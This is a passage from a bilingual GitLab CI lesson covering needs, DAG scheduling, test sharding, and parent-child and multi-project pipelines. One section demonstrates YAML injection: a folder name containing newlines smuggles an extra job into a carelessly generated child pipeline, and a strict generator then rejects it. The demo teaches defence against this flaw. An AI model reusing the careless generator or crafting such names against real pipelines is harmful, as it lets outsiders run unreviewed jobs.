console.log('Giả định: lần push này sửa api/, pipeline con của api có một job test HỎNG.');

for (const strategy of [undefined, y.api.trigger.strategy]) {
  // no strategy: green once the child pipeline is created. mirror: copy the child status.
  const jobTrigger = strategy === 'mirror' ? 'ĐỎ' : 'xanh';
  console.log(&#96;&#92;nstrategy: &#36;{strategy ?? '(không khai)'}&#96;);
  console.log(&#96;  job api (trigger)  : &#36;{jobTrigger}&#96;);
  console.log(&#96;  deploy-thu         : &#36;{jobTrigger === 'xanh' ? 'CHẠY' : 'không chạy'}&#96;);
}</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml (trigger:strategy)
Giả định: lần push này sửa api/, pipeline con của api có một job test HỎNG.

strategy: (không khai)
  job api (trigger)  : xanh
  deploy-thu         : CHẠY

strategy: mirror
  job api (trigger)  : ĐỎ
  deploy-thu         : không chạy</div>
<p>Some limits and details, from the documentation:</p>
<ul>
<li>A child can have its own children, but at most two levels of child pipelines.</li>
<li>A pipeline hierarchy holds up to 1000 downstream pipelines by default (a downstream pipeline is one triggered by another).</li>
<li><code>trigger:include</code> accepts at most three configuration files.</li>
<li>In a child pipeline, <code>$CI_PIPELINE_SOURCE</code> (what created the pipeline) is <code>parent_pipeline</code>. If the parent is a merge request pipeline, child jobs need <code>rules</code> based on <code>$CI_MERGE_REQUEST_ID</code>.</li>
<li>Child pipelines do not appear in the project's pipeline list. You see them from the parent.</li>
<li>A trigger job may use only a small set of keywords: <code>needs</code>, <code>rules</code>, <code>stage</code>, <code>variables</code>, <code>when</code>, <code>parallel</code>, <code>resource_group</code>, <code>environment</code> and a few others. No <code>script</code>.</li>
</ul>
<p><strong>Passing files from parent to child.</strong> The child is another pipeline, so it does not get the parent's artifacts automatically. Pass the parent pipeline ID down, then the child job asks for that exact job:</p>
<pre><code class="language-yaml">stages: [build, con]

build-api:
  stage: build
  script:
    - echo "ban-$CI_COMMIT_SHORT_SHA" &gt; ban.txt
  artifacts:
    paths: [ban.txt]

api-con:
  stage: con
  needs: [build-api]
  variables:
    PARENT_PIPELINE_ID: $CI_PIPELINE_ID
  trigger:
    include:
      - local: api/ci.yml
    strategy: mirror</code></pre>
<p>And this is the content of <code>api/ci.yml</code> (called <code>con-nhan.gitlab-ci.yml</code> here):</p>
<pre><code class="language-yaml">doc-ban:
  needs:
    - pipeline: $PARENT_PIPELINE_ID
      job: build-api
  script:
    - cat ban.txt</code></pre>
<p>(Both files were only re-read with js-yaml, not run on GitLab.) A job required through <code>needs:pipeline:job</code> must have succeeded, and this syntax cannot be used in a trigger job.</p>

<h3>Multi-project pipelines: calling another repository</h3>
<p>A <strong>multi-project pipeline</strong> triggers a pipeline of another project. For example, a QA team keeps the e2e suite in its own repository:</p>
<pre><code class="language-yaml">stages: [e2e]

goi-e2e:
  stage: e2e
  variables:
    BAN_CAN_THU: $CI_COMMIT_SHORT_SHA
  trigger:
    project: nhom-cua-ban/labflow-e2e
    branch: main
    strategy: mirror</code></pre>
<p>(Only re-read with js-yaml; <code>nhom-cua-ban/labflow-e2e</code> is a made-up name.)</p>
<table>
<thead><tr><th>Question</th><th>Parent-child</th><th>Multi-project</th></tr></thead>
<tbody>
<tr><td>Where the config lives</td><td>Same repository</td><td>The triggered project's repository</td></tr>
<tr><td>Where you see it</td><td>Inside the parent pipeline</td><td>In the triggered project's pipeline list</td></tr>
<tr><td><code>$CI_PIPELINE_SOURCE</code> downstream</td><td><code>parent_pipeline</code></td><td><code>pipeline</code></td></tr>
<tr><td>Permissions</td><td>Those of the current project</td><td>Whoever runs the upstream pipeline must be allowed to start pipelines downstream</td></tr>
<tr><td>Nesting limit</td><td>Two child levels</td><td>Documentation: no nesting limit (the pipelines are independent)</td></tr>
</tbody>
</table>
<p><strong>Variables going down.</strong> By default variables declared in YAML are forwarded (<code>trigger:forward:yaml_variables: true</code>), while variables typed when running a pipeline manually are not (<code>pipeline_variables: false</code>). The Jenkins counterpart is the <code>build</code> step and <code>upstream</code> from <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-2-4-trigger">lesson 2.4</a>.</p>

<h3>Dynamic child pipelines, and the attacker's view</h3>
<p>A job can <em>write</em> a YAML file and a later job runs it (a dynamic child pipeline):</p>
<pre><code class="language-yaml">stages: [sinh, chay]

sinh-cau-hinh:
  stage: sinh
  image: node:22
  script:
    - node ci/sinh-con.mjs api web &gt; con.yml
  artifacts:
    paths: [con.yml]

chay-con:
  stage: chay
  trigger:
    include:
      - artifact: con.yml
        job: sinh-cau-hinh
    strategy: mirror</code></pre>
<p>(Re-read with js-yaml; <code>ci/sinh-con.mjs</code> is a script you would write, the sample LabFlow does not have it.) Handy, but think like an attacker: if the generator glues text taken from the repository (folder names, branch names, file contents) into YAML, whoever sends a branch can <em>inject a whole new job</em>. <code>06-sinh-con.mjs</code> runs real <code>git</code> and <code>js-yaml</code> in a temporary repository ("ẩu" = careless, "chặt" = strict, "tên lạ" = odd name):</p>
<pre><code class="language-javascript">// REAL git + js-yaml: generate child pipeline config from the folders that changed.
// Run: node 06-sinh-con.mjs   (creates a temporary repo, then removes it)
import fs from 'node:fs';
import path from 'node:path';
import yaml from 'js-yaml';
import { execFileSync } from 'node:child_process';

const repo = fs.mkdtempSync(path.join(process.cwd(), 'tam-git-'));
const git = (...a) =&gt; execFileSync('git', ['-c', 'user.name=lab', '-c', 'user.email=lab@example.invalid',
  '-c', 'commit.gpgsign=false', ...a], { cwd: repo, encoding: 'utf8' });
const ghi = (tep) =&gt; {
  fs.mkdirSync(path.join(repo, path.dirname(tep)), { recursive: true });
  fs.writeFileSync(path.join(repo, tep), 'x&#92;n');
};
const thuMucDoi = () =&gt; [...new Set(git('diff', '--name-only', '-z', 'HEAD~1', 'HEAD')
  .split('&#92;0').filter((t) =&gt; t.includes('/')).map((t) =&gt; t.split('/')[0]))].sort();

// Careless way: paste the folder name straight into a YAML string.
const sinhAu = (ds) =&gt; ds.map((d, i) =&gt; &#96;test-&#36;{i + 1}:&#92;n  script:&#92;n    - npm test --prefix &#36;{d}&#92;n&#96;).join('');
// Strict way: accept only names matching a pattern, and let the library write YAML.
const KHUON = /^[a-z][a-z0-9-]{0,30}$/;
const sinhChat = (ds) =&gt; {
  const la = ds.filter((d) =&gt; !KHUON.test(d));
  if (la.length) throw new Error(&#96;tên thư mục lạ: &#36;{JSON.stringify(la[0])}&#96;);
  return yaml.dump(Object.fromEntries(ds.map((d) =&gt; [&#96;test-&#36;{d}&#96;, { script: [&#96;npm test --prefix &#36;{d}&#96;] }])));
};

try {
  git('init', '-q');
  ghi('README.md'); git('add', '-A'); git('commit', '-qm', 'goc');
  ghi('api/a.js'); ghi('web/b.js'); git('add', '-A'); git('commit', '-qm', 'sua api va web');
  console.log(&#96;thư mục đổi: &#36;{thuMucDoi().join(', ')}&#96;);
  console.log('--- con.yml (cách chặt)');
  process.stdout.write(sinhChat(thuMucDoi()));

  // An outsider sends a branch with a very odd folder name (it contains newlines).
  ghi('z&#92;nlen-may-that:&#92;n  script: [echo CHEN-VAO]&#92;n.an:&#92;n  x: 1/c.js');
  git('add', '-A'); git('commit', '-qm', 'them thu muc la');
  console.log('&#92;n--- cùng trình sinh, thư mục có tên lạ');
  console.log(&#96;cách ẩu, các job trong con.yml: &#36;{Object.keys(yaml.load(sinhAu(thuMucDoi()))).join(', ')}&#96;);
  try { sinhChat(thuMucDoi()); } catch (e) { console.log(&#96;cách chặt dừng lại — &#36;{e.message}&#96;); }
} finally {
  fs.rmSync(repo, { recursive: true, force: true });
}</code></pre>
<div class="out">thư mục đổi: api, web
--- con.yml (cách chặt)
test-api:
  script:
    - npm test --prefix api
test-web:
  script:
    - npm test --prefix web

--- cùng trình sinh, thư mục có tên lạ
cách ẩu, các job trong con.yml: test-1, len-may-that, .an
cách chặt dừng lại — tên thư mục lạ: "z&#92;nlen-may-that:&#92;n  script: [echo CHEN-VAO]&#92;n.an:&#92;n  x: 1"</div>
<p>The careless version produced a job <code>len-may-that</code> that nobody wrote. Three layers of defence: accept only names matching a pattern; let a library write the YAML (or choose from a fixed list); and never let pipelines of unknown branches touch secret variables or production runners (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-4-bien">lesson 7.4</a>, <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-4-bao-mat-gitlab">lesson 8.4</a>). Someone who can edit a branch's <code>.gitlab-ci.yml</code> can already write jobs on that branch. The real danger is a generator running with more rights than whoever supplies its data.</p>

<h3>Reading the pipeline graph</h3>
<p>Go to <strong>Build → Pipelines</strong> and open a pipeline. The details page has a <strong>Group jobs by</strong> control:</p>
<ul>
<li><strong>Stage</strong>: one column per stage.</li>
<li><strong>Job dependencies</strong>: grouped by <code>needs</code> relations; also turn on <strong>Show dependencies</strong> to draw the links. Hovering over a job highlights the jobs it depends on.</li>
<li>Downstream pipelines appear as cards to the right of the graph.</li>
<li>Mini graphs (in lists) always group by stage, so do not infer the real order from them.</li>
</ul>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1</span><span class="lz-t">First red job</span><span class="lz-d">Find the earliest red job, not the one at the end.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Follow it down</span><span class="lz-d">Which jobs were skipped because they need it? Which ran anyway, and should they have?</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Longest chain</span><span class="lz-d">From the job that ends last, walk back through the parent that ends last.</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Waiting or running?</span><span class="lz-d">A job stuck pending (waiting for a runner) means too few slots or a wrong tag, not a needs problem.</span></div>
</div>
<p>GitLab's documentation states the downside plainly: pipelines using <code>needs</code> can be more efficient, but also harder to understand and analyse.</p>

<h3>Try it step by step 3: watch the DAG on your GitLab</h3>
<p>Save <code>thu-dag.gitlab-ci.yml</code> into <code>jgc-lab/b71</code>. Jobs only <code>sleep</code> for a few dozen seconds so you have time to look:</p>
<pre><code class="language-yaml">stages: [kiem, build, thu]

default:
  image: node:22
  tags: [jgc-lab]

lint:      { stage: kiem,  script: [sleep 10] }
test-api:  { stage: kiem,  script: [sleep 20] }
test-web:  { stage: kiem,  script: [sleep 70] }
build-api: { stage: build, script: [sleep 60], needs: [lint, test-api] }
build-web: { stage: build, script: [sleep 30], needs: [lint, test-web] }
smoke-api: { stage: thu,   script: [sleep 20], needs: [build-api] }

chia-test:
  stage: kiem
  parallel: 3
  script:
    - echo "job $CI_NODE_INDEX/$CI_NODE_TOTAL"</code></pre>
<p>To see jobs running side by side, the runner must accept several at once. That number is <code>concurrent</code> in <code>config.toml</code> (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-3-runner">lesson 6.3</a>). The file lives in the runner container's volume, not in a folder on your machine, so we read and edit it with <code>docker compose exec</code>. Setting 6 is enough for the six jobs of the first stage (they only sleep, so the machine barely notices):</p>
<pre><code class="language-bash"># Run inside jgc-lab/lab. Look at the old value FIRST and write it down.
docker compose exec runner grep '^concurrent' /etc/gitlab-runner/config.toml
# Set 6 for the trial.
docker compose exec runner sed -i 's/^concurrent = .*/concurrent = 6/' /etc/gitlab-runner/config.toml</code></pre>
<p>The first command prints the current line, for example <code>concurrent = 1</code>. Write that number down. The second replaces the whole line with <code>concurrent = 6</code>. The runner reloads the file by itself, no restart needed. Then go to <code>jgc-lab/labflow</code> and push a trial branch:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Run inside jgc-lab/labflow, after copying thu-dag.gitlab-ci.yml into jgc-lab/b71.
set -euo pipefail
git switch -c thu-7-1
cp ../b71/thu-dag.gitlab-ci.yml .gitlab-ci.yml
git add .gitlab-ci.yml
git commit -m "ci: thu DAG voi needs"
git push -u origin thu-7-1</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no GitLab Runner) — on your machine you should see:</strong> in Job dependencies view, <code>build-api</code> starts running while <code>test-web</code> is still running; <code>chia-test</code> shows as three jobs <code>1/3</code>, <code>2/3</code>, <code>3/3</code>, each log printing its own number. If everything runs one by one, check <code>concurrent</code>. <strong>Done when:</strong> the start time of <code>build-api</code> is earlier than the end time of <code>test-web</code>. Afterwards run <code>git switch -</code> to return to your previous branch.</p></div>
<p>Once the trial pipeline has finished, put <code>concurrent</code> back. If you leave it at 6, your machine may later have to carry six heavy jobs at once.</p>
<pre><code class="language-bash"># After the trial, run inside jgc-lab/lab. Replace 1 with the old value you wrote down.
docker compose exec runner sed -i 's/^concurrent = .*/concurrent = 1/' /etc/gitlab-runner/config.toml</code></pre>

<h3>cuongthai.com: when you do not need this yet</h3>
<div class="note-ct"><p>cuongthai.com currently deploys with a manually run script in a fixed order, while GitHub Actions handles the lint and typecheck checks. For one person and one VPS, two or three checks in parallel are enough. A multi-level DAG pays off when there are several independent parts to build, several people pushing every day, and idle machines to run in parallel. Parent-child pipelines pay off when one CI file has become hard to read and the parts have different owners.</p></div>
<p>One thing <code>needs</code> <em>cannot</em> do: it orders jobs only <em>inside one</em> pipeline. On 03/07 and 06/07/2026 cuongthai.com had two deploy processes racing each other. Two pipelines can race however neat each DAG is; you need a "one deploy at a time" lock (<code>resource_group</code>, <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-2-environments">lesson 8.2</a>).</p>

<h3>How it is done at work</h3>
<ul>
<li><code>.gitlab-ci.yml</code> is reviewed like code. A change to the deploy job's <code>needs</code> is approved by someone who understands the pipeline.</li>
<li>Measure before optimising: record each job's duration, find the longest chain, fix that link.</li>
<li>Name jobs after the work and the part (<code>test-api</code>, not <code>job2</code>).</li>
<li>Monorepo: each team owns its child file; the parent file stays thin. Reuse config with <code>include</code> and templates in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-3-tai-su-dung">lesson 7.3</a>.</li>
<li>Typical intern tasks: "split the test suite into 3 parts", "add a scan job to the graph and make sure deploy still waits for it", "the pipeline says a needed job does not exist, fix it".</li>
</ul>

<h3>What interviewers will ask</h3>
<p><strong>1 (intern). "What is the difference between stages and needs?"</strong></p>
<ul>
<li><em>Sample answer:</em> stages group jobs, and a later stage waits for the whole earlier one. needs lets a job start as soon as the jobs it names finish, forming a DAG.</li>
<li><em>Follow-up:</em> "Why might adding needs not speed up the pipeline?" There may be only one slot, or the job you moved earlier is not on the critical path.</li>
<li><em>Common mistake:</em> saying "needs makes jobs run faster". It only makes them start earlier.</li>
</ul>
<p><strong>2 (intern/fresher). "Does parallel: 5 make tests five times faster?"</strong></p>
<ul>
<li><em>Sample answer:</em> Not by itself. You must split tests using <code>CI_NODE_INDEX</code>/<code>CI_NODE_TOTAL</code>, and every job still pays start-up time.</li>
<li><em>Follow-up:</em> "After splitting, why are tests flaky?" The parts share data or ports, or tests silently depend on run order.</li>
<li><em>Common mistake:</em> not realising the five jobs run the same suite.</li>
</ul>
<p><strong>3 (1–2 years). "You trigger a child pipeline; the child is red but the parent is green. Why?"</strong></p>
<ul>
<li><em>Sample answer:</em> A trigger job without <code>strategy</code> succeeds as soon as the child is created. Add <code>strategy: mirror</code>.</li>
<li><em>Follow-up:</em> "When would you deliberately not mirror?" When the downstream work is only a notification or a side task that must not block a release, and the team accepts that risk.</li>
<li><em>Common mistake:</em> blaming <code>allow_failure</code> without checking <code>strategy</code>.</li>
</ul>
<p><strong>4 (3+ years). "A repository with 12 services has a 40-minute pipeline. What do you do?"</strong></p>
<ul>
<li><em>Sample answer:</em> Measure each job and the time spent waiting for runners; run by what changed; DAG for independent lanes; one child per service; cache and artifacts in the right places; add capacity if the queue is the bottleneck.</li>
<li><em>Follow-up:</em> "What is the risk of running only changed services?" A shared library changes and the services that depend on it are not tested.</li>
<li><em>Common mistake:</em> adding machines before measuring.</li>
</ul>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
<li>In <code>jgc-lab/b71</code> run <code>node 01-lich.mjs</code>. Then change <code>test-web</code> in <code>phut.json</code> to 3 and guess the new critical path and total <em>before</em> running again. Put 7 back afterwards.</li>
<li>Add a job <code>quet-bi-mat</code> (secret scan) in stage <code>kiem</code> of <code>dag.gitlab-ci.yml</code>, and add <code>"quet-bi-mat": 5</code> to <code>phut.json</code>. Change <code>needs</code> so that <code>deploy-thu</code> cannot run when the scan fails. Verify with <code>02-hong.mjs</code>: change <code>hong: ['e2e-web']</code> to <code>hong: ['quet-bi-mat']</code> (rename in the two lines that print <code>e2e-web</code> as well) and read block B.</li>
<li>Run <code>node 04-chia-test.mjs</code>, add a sixth test file to <code>chia/test</code> and run again.</li>
<li>Push <code>thu-dag.gitlab-ci.yml</code> to a trial branch and open the Job dependencies view (set <code>concurrent</code> as in "Try it step by step 3", then restore the old value).</li>
</ol><p><strong>Done when:</strong> in step 1 you guessed both the path and the number; in step 2 block B prints <code>deploy-thu: KHÔNG chạy</code>; in step 3 the "gộp lại" (combined) line equals the total number of cases with <code>trùng nhau: 0</code> (zero duplicates); in step 4 you see three <code>chia-test</code> jobs and <code>build-api</code> starting before <code>test-web</code> ends.</p></div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">needs</span><span class="v">Keyword naming the jobs that must finish first; the job starts as soon as they do.</span></div>
<div class="kv"><span class="k">DAG (directed acyclic graph)</span><span class="v">The drawing of who waits for whom: one-way arrows, no loops.</span></div>
<div class="kv"><span class="k">Critical path</span><span class="v">The longest dependency chain; it decides total time when machines are plentiful.</span></div>
<div class="kv"><span class="k">parallel:matrix</span><span class="v">One job definition expands into many jobs, each with its own variables.</span></div>
<div class="kv"><span class="k">Sharding</span><span class="v">Cutting a test suite into non-overlapping parts to run side by side.</span></div>
<div class="kv"><span class="k">Parent-child pipeline</span><span class="v">A pipeline triggering another pipeline in the same project.</span></div>
<div class="kv"><span class="k">Downstream</span><span class="v">A pipeline triggered by another pipeline.</span></div>
<div class="kv"><span class="k">strategy: mirror</span><span class="v">The trigger job carries the exact status of the downstream pipeline.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li>GitLab waits stage by stage by default; <code>needs</code> lets a job go as soon as what it needs is ready.</li>
<li>A deploy job is protected only by the arrows into it, so never delete a check's name for speed.</li>
<li>A DAG saves time only when slots are idle, and only the longest chain decides the total.</li>
<li><code>parallel</code> only multiplies jobs; splitting the work is your part, and <code>needs</code> on the base name waits for every copy.</li>
<li>A trigger job with no <code>strategy</code> turns green as soon as the downstream pipeline is created; use <code>strategy: mirror</code>.</li>
<li>A YAML generator must treat data taken from the repository as untrusted.</li>
</ul>

<a class="link-card" href="https://docs.gitlab.com/ci/yaml/needs/" target="_blank" rel="noopener">
  <span class="lc-ico">🕸️</span>
  <span class="lc-body"><span class="lc-title">GitLab — needs</span><span class="lc-sub">Dependency-based pipelines and the "job does not exist in the pipeline" error.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/yaml/" target="_blank" rel="noopener">
  <span class="lc-ico">🦊</span>
  <span class="lc-body"><span class="lc-title">GitLab — CI/CD YAML syntax</span><span class="lc-sub">Reference for needs, parallel, parallel:matrix, trigger, strategy.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/yaml/matrix_expressions/" target="_blank" rel="noopener">
  <span class="lc-ico">🔢</span>
  <span class="lc-body"><span class="lc-title">GitLab — Matrix expressions</span><span class="lc-sub">Syntax for one-to-one matrix dependencies and its limits.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/pipelines/downstream_pipelines/" target="_blank" rel="noopener">
  <span class="lc-ico">🧬</span>
  <span class="lc-body"><span class="lc-title">GitLab — Downstream pipelines</span><span class="lc-sub">Parent-child, multi-project, dynamic config, passing artifacts.</span></span>
</a>
<a class="link-card" href="https://nodejs.org/api/test.html" target="_blank" rel="noopener">
  <span class="lc-ico">🟢</span>
  <span class="lc-body"><span class="lc-title">Node.js — Test runner</span><span class="lc-sub">The --test-shard flag for splitting a suite.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 7 · Bài 7.1 · needs, DAG, matrix, pipeline con</span>
<h2>needs bỏ giờ ngồi chờ, nhưng cũng bỏ luôn hàng rào mà stage từng dựng giúp bạn</h2>
<p class="lead">Bài này trả lời: làm sao cho job GitLab chạy ngay khi thứ nó cần đã xong, thay vì chờ cả stage (chặng) trước. Học xong bạn viết được <code>needs</code>, <code>parallel:matrix</code>, pipeline cha–con và đa dự án, và đọc được đồ thị pipeline để biết chỗ nào đang chậm hay đang nguy hiểm.</p>

<p>Tình huống tuần đầu thực tập: mentor bảo "pipeline lâu quá, build API xong từ sớm mà cứ đứng chờ test web, em xem rút được không". Việc này nghe nhỏ. Làm đúng thì đội đỡ chờ mỗi lần push. Làm ẩu thì bản chưa test lên thẳng môi trường thử.</p>

<div class="callout ok"><p>↪ Đã học ở <a href="/courses/github-actions/learn?lessonSlug=ga-2-2-needs">GitHub Actions 2.2 — needs</a>, <a href="/courses/github-actions/learn?lessonSlug=ga-2-5-ma-tran">2.5 — matrix</a> và <a href="/courses/github-actions/learn?lessonSlug=ga-7-1-duong-toi-han">7.1 — đường tới hạn</a>: <code>needs</code> nói job nào phải chờ job nào, ma trận nhân một job ra nhiều tổ hợp, và chuỗi phụ thuộc dài nhất quyết định tổng thời gian. Khác biệt lớn ở đây là chiều: GitHub Actions mặc định chạy song song rồi bạn <em>thêm</em> chờ bằng <code>needs</code>. GitLab mặc định chờ theo stage rồi bạn <em>bớt</em> chờ bằng <code>needs</code>.</p></div>

<p>Cần có sẵn: thư mục <code>jgc-lab</code> đã cài <code>js-yaml</code>, project <code>labflow</code> và runner tag <code>jgc-lab</code> (dựng ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">bài 0.1</a>), Node 22 trở lên. Cách viết một job đã học ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-2-gitlab-ci-yml">bài 6.2</a>.</p>

<h3>Liên tưởng: bếp nhà hàng chia ca và bếp làm theo món</h3>
<p>Bếp chia ca cứng nhắc: <em>mọi</em> món phải sơ chế xong thì <em>mọi</em> món mới được lên chảo. Rau trộn chuẩn bị mất một phút vẫn phải đợi nồi xương hầm. Bếp làm theo món thì khác: nguyên liệu của món nào đủ là món đó đi tiếp.</p>
<p><code>stages</code> là các ca. <code>needs</code> (cần) là câu "làm xong món A thì làm B ngay, không chờ hết ca". Bản vẽ ai chờ ai gọi là <strong>DAG</strong> (directed acyclic graph, đồ thị có hướng không vòng): mũi tên một chiều, và không được quay vòng. Nếu A chờ B còn B chờ A thì không ai bắt đầu được.</p>

<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Chỉ stages</span><span class="lz-t">kiem → build → thu → deploy</span><span class="lz-d">Cửa giữa hai chặng đóng cho tới khi job CHẬM NHẤT của chặng trước xong.</span></div>
<div class="lz-step"><span class="lz-k">Có needs</span><span class="lz-t">mỗi job một cửa riêng</span><span class="lz-d">build-api chỉ nhìn lint và test-api. Nó không quan tâm test-web còn đang chạy.</span></div>
<div class="lz-step"><span class="lz-k">Cái được</span><span class="lz-t">bớt giờ ngồi chờ</span><span class="lz-d">Người push biết sớm hơn API có build được không.</span></div>
<div class="lz-step"><span class="lz-k">Cái mất</span><span class="lz-t">không còn hàng rào mặc định</span><span class="lz-d">Job chỉ chờ đúng những gì bạn kể tên. Quên tên nào là mất lớp kiểm đó.</span></div>
</div>

<h3>Đồ thị của LabFlow trong bài này</h3>
<p>LabFlow (đặt phòng lab, mượn thiết bị) giả sử có hai phần: API và web. Lệnh <code>echo</code> đứng thay cho việc thật, vì bài đang học <em>thứ tự</em>; riêng <code>test-api</code> và <code>smoke-api</code> gọi hai script có sẵn trong <code>labflow/ci/</code> từ bài 0.1. Tạo thư mục <code>jgc-lab/b71</code>, lưu tệp <code>dag.gitlab-ci.yml</code>:</p>
<pre><code class="language-yaml">stages: [kiem, build, thu, deploy]

default:
  image: node:22
  tags: [jgc-lab]

lint:       { stage: kiem,  script: [echo lint] }
test-api:   { stage: kiem,  script: [./ci/test.sh] }
test-web:   { stage: kiem,  script: [echo test web] }

build-api:  { stage: build, script: [echo build api], needs: [lint, test-api] }
build-web:  { stage: build, script: [echo build web], needs: [lint, test-web] }

smoke-api:  { stage: thu,   script: [./ci/smoke.sh], needs: [build-api] }
e2e-web:    { stage: thu,   script: [echo e2e web],  needs: [build-api, build-web] }

deploy-thu: { stage: deploy, script: [echo deploy], needs: [smoke-api, e2e-web] }</code></pre>
<p>Cách viết <code>{ stage: …, script: […] }</code> trên một dòng vẫn là YAML (định dạng tệp cấu hình) bình thường, chỉ gọn hơn. <code>default</code> cho mọi job ảnh <code>node:22</code> và tag (nhãn chọn runner) <code>jgc-lab</code>.</p>
<div class="callout warn"><p><strong>Muốn chạy các tệp khác của bài trên lab:</strong> thêm <code>default: { tags: [jgc-lab] }</code> vào <em>từng</em> tệp cấu hình, kể cả tệp con (<code>api/ci.yml</code>, <code>web/ci.yml</code>) và tệp được sinh ra (trình sinh phải viết cả khối đó). Nhiều tệp ví dụ bên dưới không ghi tag, mà runner của bài 0.1 không nhận job không tag và runner dùng chung đã tắt, nên job sẽ nằm <em>pending</em>. Job trigger thì không cần runner. Gọi sang project khác thì project đó cũng phải có runner nhận được job của nó.</p></div>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">lint · test-api · test-web</div><div class="lz-nsub">Không có needs, ở stage đầu: bắt đầu ngay.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">build-api ← lint, test-api</div><div class="lz-nsub">build-web ← lint, test-web. Hai làn tách nhau.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">smoke-api ← build-api</div><div class="lz-nsub">e2e-web ← build-api, build-web (cần cả hai vì web gọi API).</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">deploy-thu ← smoke-api, e2e-web</div><div class="lz-nsub">Chỉ deploy khi cả hai phép thử đã xanh.</div></div></div>
</div>
<p><em>smoke</em> (kiểm khói) là gọi vài địa chỉ xem app còn sống không. <em>e2e</em> (end-to-end, kiểm từ đầu tới cuối) là thử cả luồng người dùng.</p>

<h3>Luật của needs, đủ dùng</h3>
<table>
<thead><tr><th>Viết</th><th>Nghĩa</th></tr></thead>
<tbody>
<tr><td><code>needs: [a, b]</code></td><td>Bắt đầu ngay khi a và b xong, dù job khác ở stage trước còn chạy.</td></tr>
<tr><td><code>needs: []</code></td><td>Không chờ ai: chạy ngay khi pipeline được tạo.</td></tr>
<tr><td>Không khai <code>needs</code></td><td>Theo stage như cũ: chờ mọi stage trước.</td></tr>
<tr><td><code>needs</code> job cùng stage</td><td>Được. Hai job cùng stage khi đó chạy nối tiếp.</td></tr>
<tr><td>Trần số lượng</td><td>Tối đa 50 job trong một danh sách <code>needs</code> trên GitLab.com; bản tự host mặc định 50, quản trị viên đổi được.</td></tr>
<tr><td>Artifact</td><td>Job có <code>needs</code> chỉ tải artifact (tệp kết quả job trước để lại) của job nó kể tên. <code>artifacts: false</code> nghĩa là chờ nhưng không tải. Artifact <strong>không đi bắc cầu</strong>: <code>deploy-thu</code> với <code>needs: [smoke-api, e2e-web]</code> không nhận artifact của <code>build-api</code>, dù cả hai job kia đều cần <code>build-api</code>. Muốn có tệp build thì kể thêm <code>build-api</code> trong <code>needs</code> của <code>deploy-thu</code>.</td></tr>
</tbody>
</table>
<p>Mặc định, job cần một job hỏng thì không chạy. Còn artifact so với cache (kho tải sẵn dùng lại) là chuyện của <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-2-cache-artifacts">bài 7.2</a>.</p>

<h3>Nếu job được cần lại không có mặt thì sao?</h3>
<p>Job có <code>rules</code> (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-4-rules">bài 6.4</a>) có thể vắng khỏi pipeline. Ví dụ <code>build-web</code> chỉ có khi sửa <code>web/</code>. Job khác vẫn <code>needs: [build-web]</code> thì GitLab không tạo được pipeline. Tài liệu ghi thông báo dạng <code>'unit_tests' job needs 'compile' job, but 'compile' does not exist in the pipeline</code>, tức "job này cần job kia, mà job kia không có". Hai cách sửa: cho hai job cùng một luật, hoặc khai <code>optional: true</code> (có thì chờ, không có thì thôi). Chỉ dùng cách thứ hai cho job được phép vắng. <strong>Đừng dùng <code>optional: true</code> cho phép kiểm bắt buộc trước deploy</strong>: khi phép kiểm bị <code>rules</code> loại, deploy vẫn chạy mà không báo lỗi nào.</p>
<pre><code class="language-yaml">stages: [kiem, build, thu]

lint:
  stage: kiem
  script: [echo lint]

build-web:
  stage: build
  script: [echo build web]
  rules:
    - changes: [web/**/*]

quet-nhanh:
  stage: thu
  needs: []
  script: [echo quet]

smoke:
  stage: thu
  needs:
    - job: lint
      artifacts: false
    - job: build-web
      optional: true
  script: [echo smoke]</code></pre>
<p>(Tệp này chỉ được đọc lại bằng js-yaml, chưa chạy trên GitLab.) <code>quet-nhanh</code> chạy ngay từ giây đầu. <code>smoke</code> chờ <code>lint</code> nhưng không tải gì của nó, và chờ <code>build-web</code> nếu job đó có mặt.</p>

<h3>Chạy thử từng bước 1: tính giờ hai kiểu</h3>
<p>Máy soạn không có GitLab, nên đây là <strong>mô phỏng</strong>: một chương trình đọc đúng tệp YAML ở trên rồi xếp lịch. Thời lượng từng job là số giả định, lưu ở <code>phut.json</code>:</p>
<pre><code class="language-json">{
  "lint": 1, "test-api": 2, "test-web": 7,
  "build-api": 6, "build-web": 3,
  "smoke-api": 2, "e2e-web": 4,
  "deploy-thu": 1
}</code></pre>
<p>Lưu bộ mô phỏng <code>mo-phong.mjs</code>:</p>
